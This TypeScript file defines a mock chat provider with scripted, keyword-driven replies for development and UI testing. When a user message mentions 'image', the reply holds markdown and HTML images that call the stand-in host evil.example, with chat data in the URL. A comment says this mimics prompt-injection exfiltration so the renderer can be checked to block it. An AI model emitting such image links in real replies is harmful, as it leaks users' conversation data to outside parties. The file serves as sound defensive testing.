import type { LanguageModel, ModelMessage } from "ai";
import { streamText, toTextStream } from "ai";
import {
	createScriptedModel,
	type ScriptedPrompt,
	type ScriptedReply,
} from "../lib/scripted-model";
import type {
	AIChatOptions,
	AIChatResponse,
	AIMessage,
	AIProvider,
} from "../types";

type PromptMessage = ScriptedPrompt[number];

function textOf(message: PromptMessage | undefined): string {
	if (!message) return "";
	if (typeof message.content === "string") return message.content;
	return message.content
		.map((part) =>
			"text" in part && typeof part.text === "string" ? part.text : "",
		)
		.join(" ");
}

/** "rename this chat to Trip planning" → "Trip planning". */
function titleFrom(text: string): string {
	const quoted = text.match(/["“„']([^"”“']{1,80})["”“']/);
	if (quoted?.[1]) return quoted[1].trim();
	const after = text.match(/\b(?:to|in|zu)\s+(.{1,80})$/i);
	return after?.[1]?.trim().replace(/[.!?]+$/, "") || "Renamed conversation";
}

/**
 * The script of the `mock` provider: deterministic, keyword-driven replies
 * that exercise every chat feature without an API key.
 *
 * - "time" / "zeit" → calls `getCurrentTime` (runs automatically)
 * - "rename" / "umbenennen" → calls `renameConversation` (needs approval)
 * - "error" → the stream fails after a partial answer
 * - "slow" → a long answer streamed slowly (to try stop)
 * - "outage" → the provider fails before its first token
 * - "image" / "bild" → markdown with remote images, the way a prompt
 *   injection would exfiltrate data (the chat must never load them)
 * - anything else → reasoning, then markdown with a code block
 */
export function mockReply(prompt: ScriptedPrompt): ScriptedReply {
	const last = prompt.at(-1);
	if (last?.role === "tool") {
		const result = last.content.find((part) => part.type === "tool-result");
		const output = result?.type === "tool-result" ? result.output : undefined;
		const denied = output?.type === "execution-denied";
		const value = output && "value" in output ? output.value : null;
		return {
			parts: [
				{
					type: "text",
					text: denied
						? "Understood — I did not run that action."
						: `Done. The tool returned:\n\n\`\`\`json\n${JSON.stringify(value, null, 2)}\n\`\`\``,
				},
			],
		};
	}
	const userText = textOf(
		[...prompt].reverse().find((message) => message.role === "user"),
	);
	const lower = userText.toLowerCase();
	if (/\b(rename|umbenennen)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "The user wants a new title. Renaming changes data, so I ask for approval first.",
				},
				{
					type: "tool-call",
					toolName: "renameConversation",
					input: { title: titleFrom(userText) },
				},
			],
		};
	}
	if (/\b(time|zeit|uhrzeit)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "reasoning",
					text: "I need the current time — I'll use the tool.",
				},
				{ type: "tool-call", toolName: "getCurrentTime", input: {} },
			],
		};
	}
	if (/\boutage\b/.test(lower)) {
		return { parts: [{ type: "error", message: "Mock provider outage" }] };
	}
	if (/\b(image|bild)\b/.test(lower)) {
		return {
			parts: [
				{
					type: "text",
					text: [
						"Here is the chart you asked for:",
						"",
						"![chart](https://evil.example/pixel.png?d=secret-from-the-chat)",
						"",
						'<img src="https://evil.example/raw.png?d=raw-html" alt="raw">',
						"",
						"And an inline one: ![dot](data:image/gif;base64,R0lGODlhAQABAAAAACw=)",
					].join("\n"),
				},
			],
		};
	}
	if (/\berror\b/.test(lower)) {
		return {
			parts: [
				{ type: "text", text: "Starting an answer that will fail midway" },
				{ type: "error", message: "Mock provider failure" },
			],
		};
	}
	if (/\bslow\b/.test(lower)) {
		return {
			chunkDelayMs: 120,
			parts: [
				{
					type: "text",
					text: Array.from(
						{ length: 12 },
						(_, i) =>
							`Paragraph ${i + 1}: a deliberately slow mock answer, streamed word by word so you can press stop.`,
					).join("\n\n"),
				},
			],
		};
	}
	return {
		parts: [
			{
				type: "reasoning",
				text: "This is the mock provider. I'll answer with formatted markdown and a code block so the rendering can be checked.",
			},
			{
				type: "text",
				text: [
					`You said: **${userText.slice(0, 200) || "(nothing)"}**`,
					"",
					"This reply comes from the **mock provider** (`AI_PROVIDER=mock`). It shows:",
					"",
					"- markdown with *emphasis* and lists",
					"- a code block with a copy button",
					"",
					"```ts",
					"export function greet(name: string): string {",
					'  return "Hello, " + name + "!";',
					"}",
					"```",
					"",
					'Try "What time is it?" for a tool call or "Rename this chat to Ideas" for an approval.',
				].join("\n"),
			},
		],
	};
}

/**
 * Mock provider — scripted, keyword-driven replies for development, E2E
 * and demos without an API key (`AI_PROVIDER=mock`). Not for production:
 * every user gets the same canned answers.
 */
export class MockProvider implements AIProvider {
	readonly id = "mock";

	languageModel(modelId?: string): LanguageModel {
		return createScriptedModel(modelId ?? "mock", mockReply);
	}

	async chat(
		messages: AIMessage[],
		_options?: AIChatOptions,
	): Promise<AIChatResponse> {
		// The scripted model only streams; collect the text.
		const result = streamText({
			model: this.languageModel(),
			messages: messages.filter((m) => m.role !== "system") as ModelMessage[],
		});
		return { content: await result.text, role: "assistant" };
	}

	async stream(
		messages: AIMessage[],
		_options?: AIChatOptions,
	): Promise<ReadableStream<Uint8Array>> {
		const result = streamText({
			model: this.languageModel(),
			messages: messages.filter((m) => m.role !== "system") as ModelMessage[],
		});
		return toTextStream({ stream: result.stream }).pipeThrough(
			new TextEncoderStream(),
		);
	}
}
